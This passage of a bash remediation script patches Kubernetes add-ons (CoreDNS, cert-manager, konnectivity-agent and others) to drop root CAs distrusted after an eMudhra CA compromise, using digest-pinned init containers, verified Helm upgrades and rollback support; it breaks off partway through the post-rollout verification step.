#!/usr/bin/env bash
# cmk-emudhra-ca-fix.sh
#
# Removes the root CAs distrusted after the eMudhra CA compromise
# (CVE-2026-111943) from the trust stores of the CMK add-ons that ship them,
# without changing any add-on's version, configuration, or Helm values:
#
#   coredns              Deployment kube-system/coredns
#   konnectivity-agent   Deployment kube-system/konnectivity-agent
#   kube-state-metrics   Deployment kube-system/kube-state-metrics
#   cert-manager         Deployments cert-manager/{cert-manager,-webhook,-cainjector}
#
# For each add-on it adds an init container that installs a clean, digest-pinned
# Alpine CA bundle into an in-memory volume, and mounts that volume read-only
# over /etc/ssl/certs in the add-on container. Each add-on is checked for
# applicability first, patched one at a time with a rolling restart, verified,
# and reported with a check mark or a cross. A failure on one add-on does not
# stop the others unless the cluster itself is unreachable. Add-ons that are not
# installed are skipped.
#
# Add-ons whose fix ships only in a new release are upgraded with helm instead:
#
#   crusoe-csi-driver    release crusoe-system/crusoe-csi-driver, to chart 0.10.27 (v0.4.21)
#   crusoe-watch-agent   release crusoe-system/crusoe-watch-agent, to chart 0.3.43
#
# and two whose fix is a new image, set on the Deployment with kubectl:
#
#   cluster-autoscaler   Deployment crusoe-system/cluster-autoscaler, to the fixed
#                        image for the cluster's Kubernetes minor
#   crusoe-lb-controller the customer-installed load balancer controller, in any
#                        namespace, to v0.0.48
#
# Where an upgrade is too risky to do unattended (a version below the supported
# upgrade floor, a private cluster, a release managed by the CMKv2 control
# plane, a helm release stuck mid-operation), the script changes nothing for that
# add-on and reports it with a cross and what to do instead.
#
# Usage:
#   ./cmk-emudhra-ca-fix.sh                      apply to every applicable add-on
#   ./cmk-emudhra-ca-fix.sh --dry-run            server-side dry run, change nothing
#   ./cmk-emudhra-ca-fix.sh --rollback           remove the fix again
#   ./cmk-emudhra-ca-fix.sh --only cert-manager  limit to one add-on or group (repeatable)
#   ./cmk-emudhra-ca-fix.sh --list               show the add-ons and their state, change nothing
#   ./cmk-emudhra-ca-fix.sh --print-patch coredns   print a patch and exit
#
# Options:
#   --init-image REF   image for the init container (default below). On a
#                      private cluster, mirror the default with
#                      `skopeo copy --all` to a registry your nodes can reach
#                      and pass that reference; the @sha256 digest is preserved.
#   --timeout DUR      rollout wait per add-on (default 5m)
#   --log-level L      debug | info | warn | error (default info). The
#                      per-step progress lines are DEBUG: hidden by default
#                      so a run reads as result lines + summary; pass
#                      --log-level debug for the full trace (the e2e does).
#   --kubeconfig PATH  passed through to kubectl and helm
#   --context NAME     passed through to kubectl and helm (as --kube-context)
#
# Requires kubectl with permission to get and patch Deployments in the
# namespaces above, and helm 3.14 or later for the version upgrades.
set -uo pipefail

INIT_IMAGE_DEFAULT="alpine:3.22@sha256:2e0b81d60597f449baa56dc25d355367869d2dca4cd57e866f1e2b52af3eb55f"
INIT_IMAGE="$INIT_IMAGE_DEFAULT"
LOG_LEVEL="info"
TIMEOUT="5m"
MODE="apply"            # apply | dry-run | rollback | list | print-patch
ONLY=()
PRINT_ADDON=""
KUBECTL_ARGS=()
HELM_ARGS=()
HELM_MIN="v3.14.0"      # --reset-then-reuse-values

# name | group | namespace | deployment | container | pod selector | needs strategy fix
ADDONS=(
  "coredns|coredns|kube-system|coredns|coredns|k8s-app=coredns|no"
  "konnectivity-agent|konnectivity-agent|kube-system|konnectivity-agent|konnectivity-agent|k8s-app=konnectivity-agent|yes"
  "kube-state-metrics|kube-state-metrics|kube-system|kube-state-metrics|kube-state-metrics|app.kubernetes.io/name=kube-state-metrics|no"
  "cert-manager-controller|cert-manager|cert-manager|cert-manager|cert-manager-controller|app.kubernetes.io/component=controller|no"
  "cert-manager-webhook|cert-manager|cert-manager|cert-manager-webhook|cert-manager-webhook|app.kubernetes.io/component=webhook|no"
  "cert-manager-cainjector|cert-manager|cert-manager|cert-manager-cainjector|cert-manager-cainjector|app.kubernetes.io/component=cainjector|no"
)

# Add-ons fixed only by a new release, upgraded with helm.
# name | namespace | release | chart repo | fixed chart version | oldest app version to upgrade from (- = any) | method | app version label | app version in the fixed chart
#   app version label  what the chart's appVersion is, shown in messages ("driver"), or - when the chart records none
#   app version in the fixed chart  shown as the "to" side of the change, so --list and --dry-run need no extra call
#   upgrade    helm upgrade --reset-then-reuse-values
#   reinstall  helm uninstall, then install the fixed chart with the same user-supplied values
#              (the CWA team's advice: avoids carrying stale config across chart versions)
# The CSI floor is the oldest driver the storage team supports (deprecation notice
# for anything below v0.4.12); the CWA team confirmed every older agent can move
# straight to the fixed chart.
# The last field is the chart tgz's sha256 (found by review, 2026-11-24:
# --version resolves through whatever index.yaml the GitHub Pages repo
# serves at run time, and an HTTP repo can republish the same version —
# whoever can write to the gh-pages branch can change what this script
# installs, the same capability the image digest pins defend against.
# The digest is verified after download, before any install.)
UPGRADES=(
  "crusoe-csi-driver|crusoe-system|crusoe-csi-driver|https://crusoecloud.github.io/crusoe-csi-driver-helm-charts/charts|0.10.27|v0.4.12|upgrade|driver|v0.4.21|57c9f97ebc020348aab65742f7dd2117fcdf3b5f2ca7715e41a048a087620264"
  "crusoe-watch-agent|crusoe-system|crusoe-watch-agent|https://crusoecloud.github.io/crusoe-watch-agent/k8s/helm-charts|0.3.43|-|reinstall|-|-|17a54fff03bcf3756859f77c0bf7126b5fc6ba93824cae1e225be8ca1ff58c77"
)
# the chart the watch agent ran BEFORE the fix — the --rollback target for
# the reinstall method. The repo (GitHub Pages) is immutable, so the pin is
# stable; the downgrade gets the same pull -> sha256 -> refuse-on-mismatch
# gate the fixed chart gets. NB: 0.3.41 already ships the CA-trust
# filtering (the crusoe-ca-trust ConfigMap, filter-ca-trust.sh and the
# SSL_CERT_FILE/SSL_CERT_DIR overrides), so the rollback does not
# re-expose the runtime — but 0.3.43 is what the advisory mandates, so the
# rollback message still says to re-run for the fixed chart.
CWA_OLD_CHART="0.3.41"
CWA_OLD_SHA="6cafc9b760dda28c0f88d68977f5d61204d5e696ca279eb51685bead961cb8f9"

# Add-ons fixed only by a new image, set with kubectl set image.
BUMPS=(cluster-autoscaler crusoe-lb-controller)
# advisory-only: reported, never changed (see the advisory sections at the end)
ADVISORIES=(cilium nvidia-gpu-operator nvidia-network-operator)

# cluster-autoscaler: Crusoe's fork, one image line per Kubernetes minor, rebuilt
# with Go 1.26.10 (k8s-autoscaler !54, !55). Same tags as k8s-cp-bootstrap's
# ca_image_tags. There is no fixed image for clusters below 1.33.
# The digest is pinned alongside the tag: the autoscaler creates and deletes VMs
# with cloud credentials, so a moved tag must not change what runs.
CA_IMAGE_REPO="ghcr.io/crusoecloud/cluster-autoscaler-crusoecloud"
ca_fixed_tag() { # $1 Kubernetes minor
  case "$1" in
    33) echo "1.33.2-crusoe.9" ;;
    34|35) echo "1.34.3-crusoe.3" ;;
  esac
}
ca_fixed_digest() { # $1 fixed tag
  case "$1" in
    1.33.2-crusoe.9) echo "sha256:502c602f407634b0d1d767b11103f2811e537f4bad0665d4b88769fe93397b3e" ;;
    1.34.3-crusoe.3) echo "sha256:f13559877ca788ff164cd6c9b7a754e1644b7061326969a3d6f73cb528a5ecfe" ;;
  esac
}

# crusoe-lb-controller: v0.0.48 is the Go 1.26.10 rebuild (crusoe-load-balancer-
# controller !52). The chart defaults to the "latest" tag, so the running version
# is read from the pod's image digest. The floor is v0.0.43: v0.0.40 renamed load
# balancers per cluster and v0.0.43 renamed firewall rules, and jumping across
# either could recreate or orphan them.
LB_IMAGE_REPO="ghcr.io/crusoecloud/crusoe-load-balancer-controller"
LB_FIXED="v0.0.48"
LB_FLOOR="v0.0.43"
LB_DIGESTS="v0.0.43=58ec4170e7b4a4bc456ee9527f151006aa4a2c63226bc1214a8f694b5ed40c2c
v0.0.44=d1a0056d993a66fc3a471c9e45d2d79dceaba6c75e2f826fc239e57831f171e7
v0.0.45=c1f3af4e03ffd03eb9d21645a81b9138d3541b786b45aa997603de4c44bc6156
v0.0.46=1d22acab14e6312736f0711e63973cf2957d1d3f3748e390c98e8fb758a00a4e
v0.0.47=b4ff87dc293460eab4787bbaf08e75cff48addb4762713f1dbff7b53e0abe5b2
v0.0.48=e21ee7ebdbcafccdfe040c7e09e9e98af45aabb2e86e63d3f8e6af555feb12e9
v0.0.49=2a319139f9c502585701e5b5beeb6c1dccfead26ec9bad06a822a7d8062b3764
v0.0.50=89c4b8f457b65969149a541ca3bcd00d18133a48b2bf188e6330a9350496513d"

# an option that takes a value must have one, and not another option in its place
need_value() { [[ $# -ge 2 && -n "$2" && "$2" != --* ]] || { echo "$1 requires a value" >&2; exit 2; }; }

while [[ $# -gt 0 ]]; do
  case "$1" in
    --dry-run) MODE="dry-run" ;;
    --rollback) MODE="rollback" ;;
    --list) MODE="list" ;;
    --only) need_value "$@"; ONLY+=("$2"); shift ;;
    --print-patch) need_value "$@"; MODE="print-patch"; PRINT_ADDON="$2"; shift ;;
    --init-image) need_value "$@"; INIT_IMAGE="$2"; shift ;;
    --timeout) need_value "$@"; TIMEOUT="$2"; shift ;;
    --log-level) need_value "$@"; LOG_LEVEL="$2"; shift ;;
    --kubeconfig) need_value "$@"; KUBECTL_ARGS+=(--kubeconfig "$2"); HELM_ARGS+=(--kubeconfig "$2"); shift ;;
    --context) need_value "$@"; KUBECTL_ARGS+=(--context "$2"); HELM_ARGS+=(--kube-context "$2"); shift ;;
    -h|--help) sed -n '2,/^set -uo/p' "$0" | sed '$d' | sed 's/^# \{0,1\}//'; exit 0 ;;
    *) echo "unknown option: $1" >&2; exit 2 ;;
  esac
  shift
done

# reject an unknown --only name up front: otherwise it matches nothing and the
# run reports a clean summary without having touched anything
for o in ${ONLY[@]+"${ONLY[@]}"}; do
  known=no
  for entry in "${ADDONS[@]}"; do IFS='|' read -r name group _ <<<"$entry"
    [[ "$o" == "$name" || "$o" == "$group" ]] && known=yes
  done
  for entry in "${UPGRADES[@]}" "${BUMPS[@]}" "${ADVISORIES[@]}"; do [[ "$o" == "${entry%%|*}" ]] && known=yes; done
  if [[ $known == no ]]; then
    echo "unknown add-on for --only: $o" >&2
    printf 'known: ' >&2; for entry in "${ADDONS[@]}" "${UPGRADES[@]}" "${BUMPS[@]}" "${ADVISORIES[@]}"; do printf '%s ' "${entry%%|*}" >&2; done
    echo "cert-manager (all three cert-manager components)" >&2
    exit 2
  fi
done

OK="OK"; BAD="FAIL"; SKIP="SKIP"; WARN="WARN"; NA="N/A"
kc() { kubectl ${KUBECTL_ARGS[@]+"${KUBECTL_ARGS[@]}"} "$@"; }
k() { local ns="$1"; shift; kc -n "$ns" "$@"; }
# ----- logging: INFO default; --log-level debug shows the progress detail
# (the per-step notes overwhelm a default run; the e2e sets debug so the
# per-cell logs carry the full trace). The default lives with the other
# option defaults ABOVE the arg loop — a default set after the loop would
# overwrite the parsed flag (found live: --log-level debug never took).
_lvl() { case "$LOG_LEVEL" in debug) echo 0;; info) echo 1;; warn) echo 2;; error) echo 3;; *) echo 1;; esac; }
log_debug() { (( $(_lvl) <= 0 )) && printf '   %s\n' "$*"; return 0; }
log_info()  { (( $(_lvl) <= 1 )) && printf '%s\n' "$*"; return 0; }
log_warn()  { (( $(_lvl) <= 2 )) && printf 'WARN %s\n' "$*"; return 0; }
log_error() { printf 'ERROR %s\n' "$*" >&2; return 0; }
# note: the per-step progress lines (DEBUG tier) — kept as an alias so the
# call sites read naturally
note() { log_debug "$*"; }
result() { printf '%s %s: %s\n' "$1" "$2" "$3"; }
# a SKIP for an add-on that is not installed on this cluster: DEBUG tier.
# The line carries no information for the customer (the add-on does not
# exist here), and a fleet-shaped cluster skips several, which overwhelmed
# the default output (found live: 7 of 13 result lines were not-installed
# skips). Still counted in the summary; shown with --log-level debug.
skip_absent() { (( $(_lvl) <= 0 )) && printf '%s %s: %s\n' "$SKIP" "$2" "$3"; skipped=$((skipped+1)); return 0; }
# an ADVISORY outcome: the add-on is exposed but fixing it is not this
# script's job (platform-owned, operator-managed, or a runbook-manual
# operation). WARN, not FAIL: a FAIL means the script's own remediation
# was blocked; an advisory means the customer needs someone else's action.
# Counted separately so the summary stays honest.
advised=0
warn_result() { printf '%s %s: %s\n' "$WARN" "$2" "$3"; advised=$((advised+1)); return 0; }
# ver_label APP_VERSION: " (driver v1.2.3)", labelled with the add-on's app version
# label (app_name) so it is never mistaken for the chart version, or nothing when the
# chart does not record one (the Watch Agent chart sets no appVersion)
ver_label() { [[ -n "$1" ]] && printf ' (%s%s)' "${app_name:+$app_name }" "$1"; return 0; }
# version_change paren|flat: the change a helm add-on would make, from -> to, for the
# chart and, when the charts record it, the app it ships:
#   paren: chart 0.10.21 → 0.10.27 (driver v0.4.12 → v0.4.21)
#   flat:  chart 0.10.21 → 0.10.27, driver v0.4.12 → v0.4.21
version_change() {
  local a=""
  if [[ -n "$app" && -n "$fixed_app" ]]; then a="${app_name:+$app_name }$app → $fixed_app"
  elif [[ -n "$app" ]]; then a="${app_name:+$app_name }$app"; fi
  if [[ -z "$a" ]]; then printf 'chart %s → %s' "$current" "$fixed"
  elif [[ "$1" == flat ]]; then printf 'chart %s → %s, %s' "$current" "$fixed" "$a"
  else printf 'chart %s → %s (%s)' "$current" "$fixed" "$a"; fi
}
hm() { helm ${HELM_ARGS[@]+"${HELM_ARGS[@]}"} "$@"; }
# The same commands as text, for the recovery hints the script prints: a user who
# ran it with --kubeconfig/--context must not paste a command that targets
# whatever cluster their current context happens to be.
# Each arg is shell-quoted, so a --kubeconfig path with spaces pastes correctly.
helm_cmd() { local s=helm a; for a in ${HELM_ARGS[@]+"${HELM_ARGS[@]}"}; do s="$s $(printf '%q' "$a")"; done; printf '%s' "$s"; }
kubectl_cmd() { local s=kubectl a; for a in ${KUBECTL_ARGS[@]+"${KUBECTL_ARGS[@]}"}; do s="$s $(printf '%q' "$a")"; done; printf '%s' "$s"; }

# ver_ge A B: version A >= version B. A leading "v" and any -/+ suffix are
# ignored; a non-numeric field counts as 0.
ver_ge() {
  local a="${1#v}" b="${2#v}" x y
  a="${a%%[-+]*}"; b="${b%%[-+]*}"
  while [[ -n "$a" || -n "$b" ]]; do
    x="${a%%.*}"; y="${b%%.*}"
    if [[ "$a" == *.* ]]; then a="${a#*.}"; else a=""; fi
    if [[ "$b" == *.* ]]; then b="${b#*.}"; else b=""; fi
    [[ "$x" =~ ^[0-9]+$ ]] || x=0
    [[ "$y" =~ ^[0-9]+$ ]] || y=0
    (( 10#$x > 10#$y )) && return 0
    (( 10#$x < 10#$y )) && return 1
  done
  return 0
}

# json_field KEY: the first string value of KEY in the one-line JSON on stdin
# (helm list -o json), without needing jq
json_field() { sed -n "s/.*\"$1\":\"\([^\"]*\)\".*/\1/p" | head -1; }

# CMKv2 clusters run add-ons from the Crusoe control plane (Kamaji + Sveltos).
# Sveltos runs in Continuous mode without drift detection, so a helm change
# made here is not reverted at once, but the next change to the add-on's spec
# on the control plane re-applies the chart version pinned there and could put
# the old version back. The version has to move on the control plane instead.
# The konnectivity agent marks such a cluster: Kamaji labels it
# kamaji.clastix.io/component in both its Deployment and DaemonSet modes, and
# CMKv1 never runs it as a DaemonSet.
cmkv2=""
is_cmkv2() {
  if [[ -z "$cmkv2" ]]; then
    # A failed probe must not be cached as "not CMKv2": that would let the
    # upgrades run on a cluster whose control plane pins them. Record the error
    # and let the caller refuse.
    local out
    # stderr captured SEPARATELY (found by review, 2026-11-24: merged into
    # out, a kubectl Warning on success — server warning headers, exec
    # credential plugins, kubeconfig deprecation notices — made the
    # -n "$out" check mark a CMKv1 cluster as CMKv2 and skip its upgrades)
    if ! out=$(kc get daemonsets,deployments -n kube-system -l kamaji.clastix.io/component -o name 2>"$tmp/cmkv2.err"); then
      cmkv2="error: cannot tell whether this is a CMKv2 cluster: $(tr -d '\n' < "$tmp/cmkv2.err")"
    elif [[ -n "$out" ]]; then
      cmkv2=yes
    elif kc -n kube-system get daemonset konnectivity-agent -o name >/dev/null 2>"$tmp/cmkv2.err"; then
      cmkv2=yes
    elif grep -q "NotFound" "$tmp/cmkv2.err" 2>/dev/null; then
      # only a NotFound means CMKv1 (found by review, 2026-11-24: the
      # fallback treated ANY error — API timeout, Forbidden, exec-
      # credential failure — as "not CMKv2" and cached it, so one
      # transient failure let the CSI upgrade, the watch-agent
      # uninstall/reinstall and the autoscaler set image run on a
      # cluster whose control plane pins them)
      cmkv2=no
    else
      cmkv2="error: cannot tell whether this is a CMKv2 cluster: $(tr -d '\n' < "$tmp/cmkv2.err")"
    fi
  fi
  [[ $cmkv2 == yes ]]
}
# cmkv2_refusal: run the probe once, in this shell (never inside $(...), where
# the cache would be lost and every check would re-probe), and set $why when the
# add-on must be left alone. An errored probe refuses: the next check must not
# re-probe and fall through to an upgrade on a cluster of unknown kind.
cmkv2_refusal() { # $1 reason used when the cluster is CMKv2
  is_cmkv2 || true
  case "$cmkv2" in
    error:*) why="${cmkv2#error: }, so it was not changed" ;;
    yes) why="$1" ;;
  esac
}

# ---------- patch generation ----------
# The init container is identical for every add-on; only the target container
# name, and (for the konnectivity agent) the rollout strategy, differ.
patch_for() { # $1 container name, $2 needs-strategy (yes|no)
  local container="$1" strategy="$2"
  echo "spec:"
  if [[ "$strategy" == yes ]]; then
    cat <<'YAML'
  # The konnectivity agent pins 3 replicas to 3 nodes with hard anti-affinity
  # and ships with the default strategy (25%/25%), which allows ZERO pods to
  # be unavailable at 3 replicas: on a 3-worker cluster no rollout can ever
  # complete. maxUnavailable 1 lets one old pod be removed first.
  strategy:
    rollingUpdate:
      maxUnavailable: 1
YAML
  fi
  cat <<YAML
  template:
    spec:
      volumes:
        - name: filtered-ca-certs
          emptyDir:
            medium: Memory
            sizeLimit: 4Mi
      containers:
        - name: ${container}
          volumeMounts:
            - name: filtered-ca-certs
              mountPath: /etc/ssl/certs
              readOnly: true
      initContainers:
        # Installs the CA bundle of a digest-pinned Alpine image (verified clean:
        # alpine 3.22.7, 118 certificates, none of the four distrusted eMudhra
        # roots) into the in-memory volume. Busybox only: no package install,
        # no network at pod start.
        - name: filter-ca-certs
          image: "${INIT_IMAGE}"
          imagePullPolicy: IfNotPresent
          command: ["/bin/sh", "-ec"]
          env:
            - name: OUT_DIR
              value: /filtered-ca-certs
          volumeMounts:
            - name: filtered-ca-certs
              mountPath: /filtered-ca-certs
          securityContext:
            # Explicitly non-root: some add-ons (cert-manager) require non-root
            # without pinning a uid, which would reject this image's default
            # root user at admission. Any uid works: the source bundle is
            # world-readable and a Kubernetes emptyDir is mode 0777.
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            runAsNonRoot: true
            runAsUser: 65534
            capabilities:
              drop: ["ALL"]
            seccompProfile:
              type: RuntimeDefault
          resources:
            requests:
              cpu: 10m
              memory: 16Mi
            limits:
              memory: 64Mi
          terminationMessagePolicy: FallbackToLogsOnError
          args:
            - |
              SRC=/etc/ssl/certs/ca-certificates.crt
              [ -s "\$SRC" ] || { echo "ca-certs: FAIL: \$SRC missing or empty" >&2; exit 1; }
              n=\$(grep -c -- '-----BEGIN CERTIFICATE-----' "\$SRC" || true)
              [ "\$n" -ge 100 ] || { echo "ca-certs: FAIL: only \$n certificates in \$SRC" >&2; exit 1; }
              cp "\$SRC" "\$OUT_DIR/ca-certificates.crt"
              echo "ca-certs: ok: installed \$n certificates from the pinned alpine 3.22 bundle"
YAML
}

# Rollback removes the init container, volume, and mount. It keeps the
# konnectivity agent's maxUnavailable 1 because the rollback is itself a
# rolling update and would deadlock without it on a 3-worker cluster.
rollback_patch_for() { # $1 container name
  cat <<YAML
spec:
  template:
    spec:
      volumes:
        - \$patch: delete
          name: filtered-ca-certs
      containers:
        - name: $1
          volumeMounts:
            - \$patch: delete
              mountPath: /etc/ssl/certs
      initContainers:
        - \$patch: delete
          name: filter-ca-certs
YAML
}

# ---------- preflight ----------
if [[ "$MODE" == print-patch ]]; then
  for entry in "${ADDONS[@]}"; do IFS='|' read -r name group ns deploy container selector strategy <<<"$entry"
    [[ "$name" == "$PRINT_ADDON" ]] && { patch_for "$container" "$strategy"; exit 0; }
  done
  echo "unknown add-on: $PRINT_ADDON" >&2
  printf 'known: ' >&2; for entry in "${ADDONS[@]}"; do printf '%s ' "${entry%%|*}" >&2; done; echo >&2
  exit 2
fi

command -v kubectl >/dev/null 2>&1 || { echo "kubectl not found in PATH" >&2; exit 2; }
if ! server=$(kc version -o json 2>/dev/null | sed -n 's/.*"gitVersion": *"\([^"]*\)".*/\1/p' | tail -1) || [[ -z "$server" ]]; then
  echo "$BAD cannot reach the cluster API with kubectl (check --kubeconfig/--context); nothing changed" >&2; exit 1
fi
echo "Cluster: Kubernetes $server"
# The watch-agent values backup is named after this cluster (its API server URL
# from the kubeconfig, read locally), so a backup left by a run against another
# cluster in the same directory is never mistaken for this one's.
cluster_id=$(kc config view --minify -o jsonpath='{.clusters[0].cluster.server}' 2>/dev/null | tr -d '[:space:]' | cksum | awk '{print $1}')
backup_path() { printf './%s-values-backup-%s.yaml' "$1" "$cluster_id"; }
case "$MODE" in
  apply)    echo "Mode:    apply (init image $INIT_IMAGE)";;
  dry-run)  echo "Mode:    dry run, nothing will change";;
  rollback) echo "Mode:    rollback";;
  list)     echo "Mode:    list, nothing will change";;
esac
echo

failures=0; applied=0; skipped=0; na=0
tmp=$(mktemp -d); trap 'rm -rf "$tmp"' EXIT

for entry in "${ADDONS[@]}"; do
  IFS='|' read -r name group ns deploy container selector strategy <<<"$entry"
  if [[ ${#ONLY[@]} -gt 0 ]]; then
    keep=no; for o in ${ONLY[@]+"${ONLY[@]}"}; do [[ "$o" == "$name" || "$o" == "$group" ]] && keep=yes; done
    [[ $keep == yes ]] || continue
  fi

  # ----- applicability -----
  if ! k "$ns" get deployment "$deploy" -o name >/dev/null 2>&1; then
    # the add-on may be installed in a different namespace (non-default Helm release)
    found_ns=$(kc get deployment -A --field-selector "metadata.name=$deploy" \
                 -o jsonpath='{range .items[*]}{.metadata.namespace}{" "}{end}' 2>/dev/null)
    set -- $found_ns
    if [[ $# -eq 1 ]]; then
      ns="$1"; note "$name: found in namespace $ns"
    elif k "$ns" get daemonset "$deploy" -o name >/dev/null 2>&1; then
      result "$SKIP" "$name" "runs as a DaemonSet managed by the Crusoe control plane; Crusoe will fix it in a control-plane release, no action needed"
      skipped=$((skipped+1)); continue
    else
      skip_absent "$SKIP" "$name" "not installed (no Deployment $ns/$deploy)"
      continue
    fi
  fi

  # resolve the container name against the live Deployment, so a chart that
  # renames it (or a different add-on version) still works
  containers=$(k "$ns" get deployment "$deploy" -o jsonpath='{range .spec.template.spec.containers[*]}{.name}{" "}{end}')
  if [[ " $containers " != *" $container "* ]]; then
    set -- $containers
    if [[ $# -eq 1 ]]; then
      note "$name: container $container not found, using the Deployment's only container $1"
      container="$1"
    else
      result "$BAD" "$name" "cannot tell which container to patch (expected $container, found: $containers)"
      failures=$((failures+1)); continue
    fi
  fi

  inits=$(k "$ns" get deployment "$deploy" -o jsonpath='{.spec.template.spec.initContainers[*].name}' 2>/dev/null)
  has_fix=no; [[ " $inits " == *" filter-ca-certs "* ]] && has_fix=yes
  replicas=$(k "$ns" get deployment "$deploy" -o jsonpath='{.spec.replicas}')

  # A Deployment owned by the Crusoe control plane (Kamaji) is re-rendered in
  # full on every control-plane reconcile (upgrades, resizes, control-plane
  # releases), so a change made here would silently disappear later. Leave it
  # to the Crusoe release that ships the fix. Rollback is still allowed, so a
  # fix applied by hand earlier can be removed.
  managed=$(k "$ns" get deployment "$deploy" -o jsonpath='{.metadata.labels.kamaji\.clastix\.io/component}' 2>/dev/null)
  if [[ -n "$managed" && "$MODE" != rollback ]]; then
    result "$SKIP" "$name" "managed by the Crusoe control plane; Crusoe will fix it in a control-plane release, no action needed"
    skipped=$((skipped+1)); continue
  fi

  # Anything else already mounted at or under /etc/ssl/certs is usually a custom
  # CA bundle. The fix's mount would replace it (mounts merge by path) and the
  # rollback would then delete it, or a file mounted inside would hide the clean
  # bundle. Leave such an add-on alone.
  custom_ca=""
  for m in $(k "$ns" get deployment "$deploy" -o jsonpath="{range .spec.template.spec.containers[?(@.name==\"$container\")].volumeMounts[*]}{.name}={.mountPath}{\" \"}{end}"); do
    case "${m#*=}" in
      /etc/ssl/certs|/etc/ssl/certs/*) [[ "${m%%=*}" != filtered-ca-certs ]] && custom_ca="$custom_ca ${m%%=*} at ${m#*=}" ;;
    esac
  done
  custom_ca_msg="the $container container already mounts${custom_ca}, likely a custom CA bundle the fix would replace; remove the distrusted roots from that bundle instead"

  # ----- list -----
  if [[ "$MODE" == list ]]; then
    image=$(k "$ns" get deployment "$deploy" -o jsonpath="{.spec.template.spec.containers[?(@.name==\"$container\")].image}")
    if [[ $has_fix == yes ]]; then result "$OK" "$name" "fix applied ($ns, $replicas replicas, $image)"; skipped=$((skipped+1))
    elif [[ -n "$custom_ca" ]]; then result "$BAD" "$name" "not fixed and will not be changed: $custom_ca_msg"; failures=$((failures+1))
    else result "$SKIP" "$name" "not fixed ($ns, $replicas replicas, $image)"; skipped=$((skipped+1)); fi
    continue
  fi

  # ----- rollback -----
  if [[ "$MODE" == rollback ]]; then
    if [[ $has_fix == no ]]; then result "$SKIP" "$name" "fix not present, nothing to roll back"; skipped=$((skipped+1)); continue; fi
    rollback_patch_for "$container" > "$tmp/$name-rollback.yaml"
    if ! k "$ns" patch deployment "$deploy" --type strategic --patch-file "$tmp/$name-rollback.yaml" >/dev/null 2>"$tmp/err"; then
      result "$BAD" "$name" "rollback patch rejected: $(tr -d '\n' < "$tmp/err")"; failures=$((failures+1)); continue
    fi
    if k "$ns" rollout status "deployment/$deploy" --timeout="$TIMEOUT" >/dev/null 2>"$tmp/err"; then
      result "$OK" "$name" "fix removed, pods rolled back"; applied=$((applied+1))
    else
      result "$BAD" "$name" "rollback applied but the rollout did not finish within $TIMEOUT; check: $(kubectl_cmd) -n $ns get pods -l $selector"
      failures=$((failures+1))
    fi
    continue
  fi

  # ----- apply / dry-run -----
  if [[ $has_fix == yes ]]; then result "$OK" "$name" "fix already applied (init container filter-ca-certs present)"; skipped=$((skipped+1)); continue; fi
  if [[ -n "$custom_ca" ]]; then result "$BAD" "$name" "not changed: $custom_ca_msg"; failures=$((failures+1)); continue; fi
  patch_for "$container" "$strategy" > "$tmp/$name.yaml"

  if [[ "$MODE" == dry-run ]]; then
    if k "$ns" patch deployment "$deploy" --type strategic --patch-file "$tmp/$name.yaml" --dry-run=server -o name >/dev/null 2>"$tmp/err"; then
      result "$OK" "$name" "patch accepted by the API server (dry run); would roll $replicas pods in $ns"
      applied=$((applied+1))
    else
      result "$BAD" "$name" "patch rejected: $(tr -d '\n' < "$tmp/err")"; failures=$((failures+1))
    fi
    continue
  fi

  log_debug "$name: applying"
  if ! k "$ns" patch deployment "$deploy" --type strategic --patch-file "$tmp/$name.yaml" >/dev/null 2>"$tmp/err"; then
    result "$BAD" "$name" "patch rejected, nothing changed: $(tr -d '\n' < "$tmp/err")"; failures=$((failures+1)); continue
  fi
  note "patched; waiting for the rolling restart (up to $TIMEOUT)"
  if ! k "$ns" rollout status "deployment/$deploy" --timeout="$TIMEOUT" >/dev/null 2>"$tmp/err"; then
    pending=$(k "$ns" get pods -l "$selector" --field-selector=status.phase!=Running -o name 2>/dev/null | head -1)
    result "$BAD" "$name" "rollout did not finish within $TIMEOUT; old pods keep serving. Inspect: $(kubectl_cmd) -n $ns logs ${pending:-<new pod>} -c filter-ca-certs ; roll back with: $0 --rollback --only $name"
    failures=$((failures+1)); continue
  fi
  # Verify: every pod of the NEW generation ran the init container successfully,
  # and the mount is live. Pods left over from the previous generation can still
  # be terminating and still match the label selector, so skip any pod whose spec
  # does not carry the init container rather than counting it as a failure.
  ready=$(k "$ns" get deployment "$deploy" -o jsonpath='{.status.readyReplicas}')
  bad_pod=""; certs=""; good=0
  for p in $(k "$ns" get pods -l "$selector" -o name); do
    k "$ns" get "$p" -o jsonpath='{.spec.initContainers[*].name}' 2>/dev/null | grep -q filter-ca-certs || continue
    # RACE-SAFE verification (found by review, 2026-11-25: reading the
    # pod log once, right after rollout status, intermittently
    # reported a healthy pod as "did not report a successful init
    # container" — the kubelet's log endpoint lags a moment after the
    # pod reports Running. The gate is now the API server's own source
    # of truth, not the log's readability: wait for the init
    # container's status to report TERMINATED with exitCode 0 (up to
    # 30s, 2s apart), THEN read the log for the certificate count —
    # with a bounded retry as the backstop, since the log endpoint
    # can still lag the status by a moment.)
    init_ok=""
    attempt=0
    while [[ $attempt -lt 15 ]]; do
      state=$(k "$ns" get "$p" -o jsonpath='{.status.initContainerStatuses[?(@.name=="filter-ca-certs")].state}' 2>/dev/null)
      # NB: kubectl's jsonpath quotes the KEY but not the number —
      # the raw status reads {"terminated":{...,"exitCode":0,...}} —
      # so the match is on "exitCode":0 with the quoted key (found
      # live, 2026-11-25: the unquoted-key form never matched a real
      # cluster; the stub must echo the same shape)
      if [[ "$state" == *terminated* && "$state" == *'"exitCode":0'* ]]; then
        init_ok=yes; break
      fi
      attempt=$((attempt+1))
      [[ $attempt -lt 15 ]] && sleep 2
    done
    if [[ "$init_ok" != yes ]]; then
      bad_pod="$p"
      continue
    fi
    line=""
    attempt=0
    while [[ $attempt -lt 15 ]]; do
      line=$(k "$ns" logs "$p" -c filter-ca-certs 2>/dev/null | grep '^ca-certs: ok' | head -1)
      [[ -n "$line" ]] && break
      attempt=$((attempt+1))
      [[ $attempt -lt 15 ]] && sleep 2
    done
    if [[ -n "$line" ]]; then
      good=$((good+1)); certs=$(echo "$line" | sed -n 's/.*installed \([0-9]*\) certificates.*/\1/p')
    else
      bad_pod="$p"
    fi
  done
  mount=$(k "$ns" get deployment "$deploy" -o jsonpath="{.spec.template.spec.containers[?(@.name==\"$container\")].volumeMounts[?(@.mountPath==\"/etc/ssl/certs\")].name}")
  why=""
  [[ -n "$bad_pod" ]] && why="pod $bad_pod did not report a successful init container"
